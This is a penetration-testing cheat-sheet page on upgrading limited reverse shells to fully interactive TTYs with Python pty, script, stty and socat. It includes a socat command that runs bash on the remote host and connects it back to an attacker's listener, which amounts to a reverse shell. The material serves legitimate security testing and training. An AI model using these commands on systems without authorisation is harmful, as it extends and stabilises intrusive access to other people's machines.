---
menu: Upgrade to Full TTY
title: Upgrade Simple Shells to Fully Interactive TTYs
description: Upgrade a reverse shell to a full TTY with Python 3 or script, then use stty to get working Ctrl+C, tab completion and the right terminal size.
weight: 402
---

# Upgrade to Fully Interactive TTYs

## At a Glance

More often than not, reverse, or bind shells are shells with limited interactive capabilities. Meaning no job control, no auto-completion, and, most important, poor signal handling: `Ctrl+C` stops the local listener, and the connection with it, instead of the running command. To fully leverage the shell it is convenient to upgrade to an interactive TTY with extended features.

Run each step separately:

```sh
# 1. Remote shell: spawn a TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. Press Ctrl+Z to suspend the listener, then in the local terminal
stty size
stty raw -echo && fg

# 3. Press Enter, then in the remote shell
export TERM=xterm-256color
stty rows 40 cols 132
```

Replace `40` and `132` with the rows and columns printed by `stty size`, and keep `xterm-256color` unless your local `$TERM` is different and the remote host knows it.

{{<note>}}
To check if the shell is attached to a terminal use the `tty` command.
{{</note>}}

## Spawn a TTY

Any of these is enough for commands that need a terminal to ask for a password, like `sudo` or `ssh`. `Ctrl+C` still closes the connection until the [terminal is fully interactive](#fully-interactive-tty).

### Python PTY Module [^python-pty-module]

Spawn `/bin/bash` using [Python's PTY module](https://docs.python.org/3/library/pty.html), and connect its terminal to the standard I/O of the current shell.

```sh
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

On older systems without `python3`, try `python`.

### Shell to Bash

Without Python, upgrade from shell to bash with `script`[^script].

```sh
SHELL=/bin/bash script -q /dev/null
```

## Fully Interactive TTY

Suspend the listener (`^Z`) to return to the local shell, check the size of the **local** terminal, update its line settings with `stty`[^stty] and bring the remote shell back.

```sh
stty size
stty raw -echo && fg
```

Keep `stty raw -echo` and `fg` on the same line. In zsh, the default shell in Kali and macOS, entering them separately changes the terminal settings in between, and `Enter` stops working.

Press `Enter` to get the prompt back, then set the terminal type and size in the remote shell. The size usually starts at `0 0`, and full-screen programs like `vim` or `less` need both to display properly.

```sh
export TERM=xterm-256color
stty rows 40 cols 132
```

If the output is still misaligned, run `reset`. Set `TERM` first, otherwise it may fail with `unknown terminal type`.

### Exit the Shell

The first `exit` closes the TTY and returns to the original remote shell. The local terminal is still in raw mode, so `Enter` may not work there: type `exit` again and press `Ctrl+J`. If it hangs, press `Ctrl+J` once more. Back in the local shell, restore the terminal.

```sh
stty sane
```

## Socat [^socat]

If `socat` is available on both ends, it provides an interactive TTY from the start. Check the local terminal size with `stty size` before starting the listener.

Listener:

```sh
socat file:`tty`,raw,echo=0 tcp-listen:{{< param "war.lport" >}}
```

Remote host:

```sh
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{{< param "war.lhost" >}}:{{< param "war.lport" >}}
```

Set the [terminal type and size](#fully-interactive-tty) here too.

[^python-pty-module]: “Pty — Pseudo-Terminal Utilities.” Python 3 Documentation, https://docs.python.org/3/library/pty.html.
[^script]: “Script.” Linux Manual Page, https://man7.org/linux/man-pages/man1/script.1.html.
[^stty]: “Stty.” Linux Manual Page, https://man7.org/linux/man-pages/man1/stty.1.html.
[^socat]: “Socat.” Socat Manual Page, http://www.dest-unreach.org/socat/doc/socat.html.
